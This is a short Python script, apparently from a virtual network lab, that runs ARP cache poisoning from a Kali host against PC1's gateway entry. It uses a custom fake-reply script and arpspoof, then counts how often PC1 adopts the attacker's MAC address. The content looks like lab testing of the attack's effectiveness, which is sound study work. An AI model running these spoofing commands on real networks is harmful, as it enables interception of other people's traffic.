import sys, time, re; sys.path.insert(0, '.')
from sw import *
import kali
pc1 = VP('PC1')

def gw():
    a = pc1.run('show arp'); m = re.search(r'([0-9a-f:]{17})\s+10\.0\.10\.1\b', a); return m.group(1) if m else None

pc1.run('clear arp'); pc1.run('ping 10.0.10.1 -c 1')
print('previous real entry:', gw())
kali.background('python3 /tmp/req.py reply', '/tmp/r.log'); time.sleep(10)
print('after 10 s of fake replies WITHOUT flushing cache:', gw())
pc1.run('clear arp'); time.sleep(2)
print('after flushing cache with fake replies active:', gw(), '| then after ping:', (pc1.run('ping 10.0.10.1 -c 1') and gw()))
kali.run('pkill -f /tmp/req.py; true'); pc1.run('clear arp')
# arpspoof (2 s) against empty cache, 5 attempts
ok = 0
kali.background('arpspoof -i eth0 -t 10.0.10.11 10.0.10.1', '/tmp/a.log')
for i in range(5):
    pc1.run('clear arp'); pc1.run('ping 10.0.10.1 -c 1'); g = gw(); ok += g == '00:50:56:00:10:66'; print('arpspoof attempt', i + 1, g)
kali.run('killall -INT arpspoof; sleep 5; killall -q arpspoof; true'); pc1.run('clear arp')
print('arpspoof won', ok, 'of 5')
